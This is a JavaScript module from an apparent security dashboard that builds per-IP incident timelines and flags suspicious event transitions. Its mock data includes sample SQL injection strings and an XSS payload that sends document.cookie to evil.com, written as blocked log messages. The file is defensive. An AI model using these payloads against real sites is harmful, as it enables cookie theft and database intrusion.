/**
 * incidentTimeline.js
 * Builds a chronological event timeline for a given IP address or alert ID.
 * Pulls from the in-memory alert store and the correlation engine's event buffer.
 *
 * Each timeline event has:
 * {
 *   id          : string
 *   timestamp   : ISO-8601
 *   eventType   : string
 *   action      : string          human-readable action label
 *   sourceIp    : string
 *   targetIp    : string | null
 *   user        : string | null
 *   severity    : string
 *   status      : string
 *   message     : string
 *   isSuspicious: boolean         true if this transition is anomalous
 *   tags        : string[]
 * }
 */

import { getStoredAlerts } from './detectionEngine/index.js';

// ─── Suspicious transition detector ──────────────────────────────────────────

const SUSPICIOUS_SEQUENCES = [
  // Failed logins followed by success
  { from: 'Failed Login',    to: 'Successful Login',            label: 'Credential stuffing suspected' },
  { from: 'Port Scan',       to: 'SQL Injection Attempt',       label: 'Recon → exploitation' },
  { from: 'Port Scan',       to: 'Brute Force Attack',          label: 'Recon → brute force' },
  { from: 'Malware Detected',to: 'Suspicious Traffic',          label: 'Possible C2 communication' },
  { from: 'Unauthorized Access', to: 'Data Exfiltration',       label: 'Privilege abuse → exfiltration' },
  { from: 'Successful Login',to: 'Data Exfiltration',           label: 'Post-auth data theft' },
];

function detectSuspiciousTransition(prevEvent, currEvent) {
  if (!prevEvent) return null;
  const match = SUSPICIOUS_SEQUENCES.find(
    (s) => s.from === prevEvent.eventType && s.to === currEvent.eventType
  );
  return match ? match.label : null;
}

// ─── Action label builder ─────────────────────────────────────────────────────

function buildActionLabel(eventType, status) {
  const map = {
    'Failed Login':                  'Login attempt failed',
    'Successful Login':              'Login succeeded',
    'Port Scan':                     'Port scan detected',
    'Brute Force Attack':            'Brute force attack',
    'SQL Injection Attempt':         'SQL injection attempt',
    'XSS Attack':                    'XSS attack attempt',
    'Malware Detected':              'Malware signature matched',
    'Data Exfiltration':             'Data exfiltration detected',
    'Suspicious Traffic':            'Suspicious traffic observed',
    'Unauthorized Access':           'Unauthorized access attempt',
    'Privilege Escalation Attempt':  'Privilege escalation attempt',
    'DDoS Attack':                   'DDoS attack detected',
    'Port Scan Detected':            'Port scan detected',
    'Brute Force Attack Detected':   'Brute force attack',
    'AI Detected Threat — Unusual Pattern':    'AI anomaly detected',
    'AI Detected Threat — Anomalous Behavior': 'AI anomaly detected',
    'Credential Stuffing Attack':    'Credential stuffing sequence',
    'Reconnaissance Followed by Exploitation': 'Recon → exploit chain',
    'Lateral Movement Detected':     'Lateral movement detected',
    'Data Staging and Exfiltration': 'Data staging detected',
    'Impossible Travel Detected':    'Impossible travel detected',
    'Malware C2 Communication Pattern': 'C2 communication detected',
  };
  return map[eventType] ?? eventType;
}

// ─── Mock timeline generator ──────────────────────────────────────────────────
// Used when the alert store has no events for the requested IP.

const MOCK_SEQUENCES = {
  '203.0.113.45': [
    { offset: -3600, eventType: 'Port Scan',       severity: 'medium', status: 'blocked',       message: 'Port scan across 15 ports detected' },
    { offset: -3200, eventType: 'Port Scan',       severity: 'medium', status: 'blocked',       message: 'Continued port probing on ports 22, 80, 443' },
    { offset: -2800, eventType: 'Failed Login',    severity: 'high',   status: 'blocked',       message: 'Failed SSH login attempt (attempt 1/7)' },
    { offset: -2600, eventType: 'Failed Login',    severity: 'high',   status: 'blocked',       message: 'Failed SSH login attempt (attempt 2/7)' },
    { offset: -2400, eventType: 'Failed Login',    severity: 'high',   status: 'blocked',       message: 'Failed SSH login attempt (attempt 3/7)' },
    { offset: -2200, eventType: 'Brute Force Attack', severity: 'high', status: 'blocked',      message: 'Brute force threshold exceeded — IP flagged' },
    { offset: -1800, eventType: 'Successful Login',severity: 'critical',status: 'investigating',message: 'Login succeeded after repeated failures — credential stuffing suspected' },
    { offset: -900,  eventType: 'Data Exfiltration',severity:'critical',status: 'blocked',      message: 'Large outbound transfer (142 MB) to unknown host' },
  ],
  '185.220.101.5': [
    { offset: -7200, eventType: 'Port Scan',            severity: 'medium', status: 'blocked',  message: 'Tor exit node scanning ports 80, 443, 8080' },
    { offset: -6800, eventType: 'SQL Injection Attempt',severity: 'high',   status: 'blocked',  message: "GET /search?q=' UNION SELECT * FROM users--" },
    { offset: -6400, eventType: 'SQL Injection Attempt',severity: 'high',   status: 'blocked',  message: "POST /login: ' OR 1=1--" },
    { offset: -5800, eventType: 'XSS Attack',           severity: 'medium', status: 'blocked',  message: '<script>document.location=\'http://evil.com/steal?c=\'+document.cookie</script>' },
    { offset: -5200, eventType: 'Unauthorized Access',  severity: 'high',   status: 'blocked',  message: 'Attempted access to /admin/config without authentication' },
  ],
};

function buildMockTimeline(ip) {
  const sequence = MOCK_SEQUENCES[ip];
  if (!sequence) {
    // Generic timeline for unknown IPs
    const now = Date.now();
    return [
      { id: '1', timestamp: new Date(now - 3600000).toISOString(), eventType: 'Port Scan',    severity: 'medium', status: 'blocked',       sourceIp: ip, message: 'Initial port scan detected', isSuspicious: false, tags: ['recon'] },
      { id: '2', timestamp: new Date(now - 2400000).toISOString(), eventType: 'Failed Login', severity: 'high',   status: 'blocked',       sourceIp: ip, message: 'Multiple failed login attempts', isSuspicious: false, tags: ['auth'] },
      { id: '3', timestamp: new Date(now - 1200000).toISOString(), eventType: 'Suspicious Traffic', severity: 'medium', status: 'investigating', sourceIp: ip, message: 'Unusual traffic pattern observed', isSuspicious: true, suspiciousLabel: 'Anomalous behaviour after failed logins', tags: ['network'] },
    ];
  }

  const now = Date.now();
  const events = sequence.map((e, i) => ({
    id:          String(i + 1),
    timestamp:   new Date(now + e.offset * 1000).toISOString(),
    eventType:   e.eventType,
    action:      buildActionLabel(e.eventType, e.status),
    sourceIp:    ip,
    targetIp:    null,
    user:        null,
    severity:    e.severity,
    status:      e.status,
    message:     e.message,
    isSuspicious: false,
    suspiciousLabel: null,
    tags:        [],
  }));

  // Mark suspicious transitions
  for (let i = 1; i < events.length; i++) {
    const label = detectSuspiciousTransition(events[i - 1], events[i]);
    if (label) {
      events[i].isSuspicious     = true;
      events[i].suspiciousLabel  = label;
    }
  }

  return events;
}

// ─── Live timeline from alert store ──────────────────────────────────────────

function buildLiveTimeline(ip, alerts) {
  const relevant = alerts
    .filter((a) => (a.source ?? a.source_ip) === ip)
    .sort((a, b) => new Date(a.timestamp) - new Date(b.timestamp));

  if (relevant.length === 0) return null;

  const events = relevant.map((a, i) => ({
    id:          String(a.id ?? i),
    timestamp:   a.timestamp ?? new Date().toISOString(),
    eventType:   a.title ?? a.event_type ?? 'Unknown',
    action:      buildActionLabel(a.title ?? a.event_type ?? '', a.status),
    sourceIp:    a.source ?? a.source_ip ?? ip,
    targetIp:    null,
    user:        a.user ?? null,
    severity:    a.severity ?? 'low',
    status:      a.status ?? 'unknown',
    message:     a.description ?? a.message ?? '',
    isSuspicious: false,
    suspiciousLabel: null,
    tags:        a.tags ?? [],
  }));

  // Mark suspicious transitions
  for (let i = 1; i < events.length; i++) {
    const label = detectSuspiciousTransition(events[i - 1], events[i]);
    if (label) {
      events[i].isSuspicious    = true;
      events[i].suspiciousLabel = label;
    }
  }

  return events;
}

// ─── Public API ───────────────────────────────────────────────────────────────

/**
 * Get the incident timeline for a specific IP address.
 */
export function getTimelineForIp(ip) {
  const alerts = getStoredAlerts();
  const live   = buildLiveTimeline(ip, alerts);
  return live ?? buildMockTimeline(ip);
}

/**
 * Get a summary of all IPs that have timeline data.
 */
export function getTimelineIps() {
  const alerts = getStoredAlerts();
  const ips    = [...new Set(alerts.map((a) => a.source ?? a.source_ip).filter(Boolean))];

  // Always include the mock IPs so the UI has something to show
  const mockIps = Object.keys(MOCK_SEQUENCES);
  const all     = [...new Set([...ips, ...mockIps])];

  return all.map((ip) => {
    const events = getTimelineForIp(ip);
    const hasSuspicious = events.some((e) => e.isSuspicious);
    const maxSev = events.reduce((max, e) => {
      const order = { critical: 4, high: 3, medium: 2, low: 1, info: 0 };
      return (order[e.severity] ?? 0) > (order[max] ?? 0) ? e.severity : max;
    }, 'low');
    return { ip, eventCount: events.length, hasSuspicious, maxSeverity: maxSev };
  });
}
